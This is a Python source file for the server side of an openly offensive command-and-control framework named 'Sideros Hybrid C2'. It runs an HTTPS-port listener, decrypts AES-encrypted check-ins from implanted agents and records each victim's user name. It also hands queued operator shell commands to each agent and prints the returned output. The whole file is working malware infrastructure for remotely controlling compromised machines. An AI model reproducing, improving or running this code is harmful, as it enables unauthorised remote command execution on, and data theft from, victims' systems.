import http.server
import json
import base64
import threading
import sys
import os
import hashlib
from cryptography.hazmat.primitives.ciphers import Cipher, algorithms, modes
from cryptography.hazmat.primitives import padding
from cryptography.hazmat.backends import default_backend

# --- KEY SYNCHRONIZATION ---
try:
    with open("secret.key", "rb") as f:
        KEY = f.read()
    if len(KEY) != 32:
        KEY = hashlib.sha256(KEY).digest()
    print(f"[*] Successfully loaded AES-256 key from secret.key: {KEY.hex()}")
except FileNotFoundError:
    print("[!] ERROR: secret.key not found. You must run the builder first!")
    sys.exit(1)

def sideros_crypt(data, key):
    """AES-256-CBC encrypt → base64(IV + ciphertext)"""
    if isinstance(data, str):
        data = data.encode()
    iv = os.urandom(16)
    padder = padding.PKCS7(128).padder()
    padded = padder.update(data) + padder.finalize()
    cipher = Cipher(algorithms.AES(key), modes.CBC(iv), backend=default_backend())
    encryptor = cipher.encryptor()
    ct = encryptor.update(padded) + encryptor.finalize()
    return base64.b64encode(iv + ct).decode()

def sideros_decrypt(b64_data, key):
    """AES-256-CBC decrypt from base64(IV + ciphertext)"""
    try:
        raw = base64.b64decode(b64_data)
        if len(raw) < 32:
            return None
        iv, ct = raw[:16], raw[16:]
        cipher = Cipher(algorithms.AES(key), modes.CBC(iv), backend=default_backend())
        decryptor = cipher.decryptor()
        padded = decryptor.update(ct) + decryptor.finalize()
        unpadder = padding.PKCS7(128).unpadder()
        data = unpadder.update(padded) + unpadder.finalize()
        return data.decode(errors="ignore")
    except Exception:
        return None

def help_menu():
    print("\n" + "=" * 40)
    print("      SIDEROS HYBRID C2 HELP (AES-256)")
    print("=" * 40)
    print(" list              - Show all active beacons")
    print(" interact <ID>     - Focus on a specific agent")
    print(" back              - Unfocus agent (return to main)")
    print(" help              - Display this menu")
    print(" exit              - Close the C2 server")
    print("-" * 40)
    print(" While interacting, any other text sent")
    print(" is executed as a shell command (CMD/PS).")
    print("=" * 40 + "\n")

class SiderosHandler(http.server.BaseHTTPRequestHandler):
    def log_message(self, format, *args):
        return

    def do_POST(self):
        try:
            content_length = int(self.headers["Content-Length"])
            post_data = self.rfile.read(content_length).decode()
            decrypted_raw = sideros_decrypt(post_data, KEY)

            if not decrypted_raw:
                self.send_response(400)
                self.end_headers()
                return

            decrypted_data = json.loads(decrypted_raw)

            if self.path == "/sync":
                aid = decrypted_data["id"]
                if aid not in self.server.agents:
                    print(f"\n[*] New Agent Check-in: {aid} ({decrypted_data['user']})")
                    self.server.agents[aid] = decrypted_data

                cmd = "IDLE"
                if aid in self.server.tasks and self.server.tasks[aid]:
                    cmd = self.server.tasks[aid].pop(0)

                self.send_response(200)
                self.end_headers()
                self.wfile.write(sideros_crypt(cmd, KEY).encode())

            elif self.path == "/results":
                output = base64.b64decode(decrypted_data["output"]).decode(errors="replace")
                print(f"\n[!] Response from {decrypted_data['id']}:\n{'-'*30}\n{output}\n{'-'*30}")
                self.send_response(200)
                self.end_headers()
        except Exception:
            self.send_response(500)
            self.end_headers()

def run_c2():
    server = http.server.HTTPServer(("0.0.0.0", 443), SiderosHandler)
    server.agents, server.tasks = {}, {}
    threading.Thread(target=server.serve_forever, daemon=True).start()
    print("[*] SIDEROS HYBRID C2 Online (AES-256-CBC). Type 'help' for commands.")

    selected = None
    while True:
        try:
            prompt = f"sideros ({selected}) > " if selected else "sideros > "
            cmd = input(prompt).strip()
            if not cmd:
                continue

            if cmd == "help":
                help_menu()
            elif cmd == "list":
                if not server.agents:
                    print("[-] No active agents.")
                else:
                    for a in server.agents:
                        print(f" - {a}")
            elif cmd == "back":
                selected = None
            elif cmd.startswith("interact "):
                try:
                    target = cmd.split(" ")[1]
                    if target in server.agents:
                        selected = target
                        print(f"[*] Interacting with {selected}")
                    else:
                        print(f"[-] Agent {target} not found.")
                except IndexError:
                    print("[-] Usage: interact <AGENT_ID>")
            elif selected and cmd:
                if selected not in server.tasks:
                    server.tasks[selected] = []
                server.tasks[selected].append(cmd)
                print(f"[*] Tasked {selected}: {cmd}")
            elif cmd == "exit":
                sys.exit(0)
            else:
                print("[-] Unknown command. Type 'help' for options.")
        except KeyboardInterrupt:
            sys.exit(0)

if __name__ == "__main__":
    run_c2()
